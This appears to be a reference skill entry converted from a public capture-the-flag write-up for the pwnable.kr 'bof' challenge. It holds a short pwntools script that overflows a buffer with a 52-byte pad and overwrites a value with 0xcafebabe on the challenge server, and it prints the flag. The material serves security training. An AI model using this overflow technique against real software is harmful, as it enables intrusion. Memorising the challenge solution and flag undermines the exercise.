---
id: challenge-pwnable-kr-466872
name: pwnable kr
description: Public write-up for pwnable kr.
category: pwn
triggers: [pwnable kr, general, unknown, pwnable]
tools: [python, pwntools, gdb, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-obsidian-9d58dff5aed2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# pwnable kr

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-obsidian-9d58dff5aed2.json` (`TECH-C3ACCC206792DE86`)
**Source validation:** `imported`

## When to use

- pwnable kr
- general
- Unknown

## Steps

### 1. bof

Flag: daddy, I just pwned a buFFer :)

```python
from pwn import *

# io = gdb.debug('./bof.1', 'b*func+40')
# io = process('./bof.1')
io = remote('pwnable.kr', 9000)

io.sendline(cyclic(52)+p32(0xcafebabe))
io.interactive()
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
